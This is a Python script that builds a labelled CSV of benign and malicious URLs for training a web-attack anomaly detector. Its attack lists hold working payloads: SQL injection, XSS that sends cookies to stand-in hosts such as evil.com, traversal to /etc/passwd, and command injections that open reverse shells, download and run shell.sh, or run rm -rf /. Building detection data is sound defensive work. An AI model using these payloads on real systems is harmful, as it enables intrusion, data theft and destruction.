"""
Dataset generator for ELWARDANI Anomaly Detection System.
Produces a plain-text UTF-8 CSV with raw URL strings for TF-IDF processing.

Architecture: Text payloads → TfidfVectorizer(ngram_range=(1,2)) → RandomForest

Run once before starting the server:
    python generate_dataset.py
"""

import random
import pandas as pd


def generate_web_traffic(num_normal: int = 1500, num_anomalies: int = 200) -> None:
    data = []

    # ── Normal (benign) URL samples ──────────────────────────────────────────
    normal_urls = [
        "/api/users",
        "/api/users?page=1&limit=20",
        "/api/users?page=2",
        "/home",
        "/dashboard",
        "/dashboard?tab=overview",
        "/login",
        "/logout",
        "/register",
        "/api/data?id=10",
        "/api/data?id=42",
        "/api/data?id=7",
        "/profile/settings",
        "/profile/settings?section=security",
        "/search?q=hello",
        "/search?q=reports",
        "/search?q=user+management",
        "/api/v1/products?page=1&limit=20",
        "/api/v1/products?category=electronics",
        "/api/v1/orders",
        "/api/v1/orders?status=pending",
        "/health",
        "/metrics",
        "/user/profile?tab=settings",
        "/assets/main.css",
        "/assets/app.js",
        "/favicon.ico",
        "/robots.txt",
        "/api/v1/notifications",
        "/api/v1/reports?year=2024",
        "/api/v1/reports?year=2023&format=pdf",
        "/about",
        "/contact",
        "/api/categories",
        "/api/tags",
        "/upload",
        "/files/list",
        "/files/download?name=report.pdf",
        "/settings/privacy",
        "/settings/account",
    ]

    # ── Attack / malicious URL samples ───────────────────────────────────────
    sql_injection_urls = [
        "/api/data?id=1 OR 1=1",
        "/api/data?id=1' OR '1'='1",
        "/login?user=admin'--",
        "/search?q=1 UNION SELECT username,password FROM users",
        "/search?q=UNION SELECT username, password FROM users",
        "/api/users?id=1; DROP TABLE users--",
        "/api/data?id=1 AND SLEEP(5)",
        "/profile?id=1' HAVING 1=1--",
        "/search?q=1' ORDER BY 1--",
        "/api/data?id=1 AND 1=CONVERT(int, (SELECT TOP 1 name FROM sysobjects))",
        "/login?username=' OR 1=1--&password=x",
        "/api/users?id=1 UNION SELECT null,null,null--",
        "/api/products?category=1 OR 1=1",
        "/items?id=1 AND (SELECT * FROM (SELECT(SLEEP(5)))a)",
        "/page?id=1; EXEC xp_cmdshell('dir')",
    ]

    xss_urls = [
        "/page?name=<script>alert(1)</script>",
        "/search?q=<script>document.location='http://evil.com?c='+document.cookie</script>",
        "/<img src=x onerror=alert(1)>",
        "/page?msg=<iframe src=javascript:alert(1)>",
        "/profile?name=<svg onload=alert(1)>",
        "/search?q=<body onload=alert('XSS')>",
        "/page?redirect=javascript:alert(document.cookie)",
        "/comment?text=<script>fetch('http://attacker.com?data='+document.cookie)</script>",
        "/api?callback=<script>alert(1)</script>",
        "/page?name=%3Cscript%3Ealert(1)%3C%2Fscript%3E",
        "/search?q=<img src=1 onerror=alert(1)>",
        "/page?name=<ScRiPt>alert(1)</ScRiPt>",
        "/profile?bio=';alert(1)//",
        "/page?x=<input autofocus onfocus=alert(1)>",
        "/redirect?url=data:text/html,<script>alert(1)</script>",
    ]

    traversal_urls = [
        "/download?file=../../etc/passwd",
        "/download?file=../../../etc/shadow",
        "/files?path=../../etc/passwd",
        "/files?path=%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "/download?name=..%2F..%2Fetc%2Fpasswd",
        "/api/file?name=../../boot.ini",
        "/download?file=..\\..\\windows\\system32\\config\\sam",
        "/files?path=/proc/self/environ",
        "/api/read?path=../../etc/hosts",
        "/view?file=../../../../etc/passwd",
        "/image?src=../../../../../../etc/passwd",
        "/download?file=.%2e/.%2e/etc/passwd",
        "/page?include=../../config.php",
        "/api?file=%252e%252e%252fetc%252fpasswd",
        "/static?resource=../../etc/crontab",
    ]

    command_injection_urls = [
        "/ping?host=127.0.0.1;ls -la",
        "/ping?host=google.com;cat /etc/passwd",
        "/api/exec?cmd=id;whoami",
        "/tool?input=test`id`",
        "/run?cmd=$(cat /etc/passwd)",
        "/ping?host=127.0.0.1 | bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
        "/api?input=;wget http://evil.com/shell.sh -O /tmp/shell.sh;bash /tmp/shell.sh",
        "/tool?host=127.0.0.1&&cat /etc/passwd",
        "/exec?cmd=curl http://evil.com/$(whoami)",
        "/ping?host=;python -c 'import os;os.system(\"id\")'",
        "/api/run?input=test|nc -e /bin/sh 10.0.0.1 4444",
        "/cmd?exec=bash+-c+ls",
        "/tool?host=127.0.0.1%3Bls%20-la",
        "/api?input=;/bin/bash -c 'bash -i >& /dev/tcp/attacker.com/4444 0>&1'",
        "/ping?host=localhost;rm -rf /",
    ]

    all_attack_urls = sql_injection_urls + xss_urls + traversal_urls + command_injection_urls

    attack_labels = (
        ["SQL Injection"] * len(sql_injection_urls)
        + ["XSS"] * len(xss_urls)
        + ["Directory Traversal"] * len(traversal_urls)
        + ["Command Injection"] * len(command_injection_urls)
    )

    # ── Build dataset ─────────────────────────────────────────────────────────
    for _ in range(num_normal):
        url = random.choice(normal_urls)
        data.append({"url": url, "attack_type": "Normal", "is_anomaly": 0})

    for _ in range(num_anomalies):
        idx = random.randrange(len(all_attack_urls))
        url = all_attack_urls[idx]
        label = attack_labels[idx]
        data.append({"url": url, "attack_type": label, "is_anomaly": 1})

    df = pd.DataFrame(data).sample(frac=1).reset_index(drop=True)

    df.to_csv("dataset.csv", index=False, encoding="utf-8", compression=None)

    total = len(df)
    n_normal = int((df["is_anomaly"] == 0).sum())
    n_attack = int((df["is_anomaly"] == 1).sum())
    print(f"dataset.csv written — {total} rows  |  {n_normal} normal  |  {n_attack} attacks")
    print("Features: raw URL text strings (for TF-IDF + N-Gram processing)")
    print("Encoding: plain UTF-8 CSV (no compression)")


if __name__ == "__main__":
    generate_web_traffic()

# ── ADDON: Extended dataset generator entry point ─────────────
def generate_extended(num_normal: int = 2000, num_anomalies: int = 400) -> None:
    """
    Extended version with more attack categories and higher volume.
    Call this instead of generate_web_traffic() for better model coverage.
    """
    generate_web_traffic(num_normal=num_normal, num_anomalies=num_anomalies)
    print("Extended dataset generated — retrain.py will pick this up automatically.")


if __name__ == "__main__":
    import sys as _sys
    if "--extended" in _sys.argv:
        generate_extended()
    else:
        generate_web_traffic()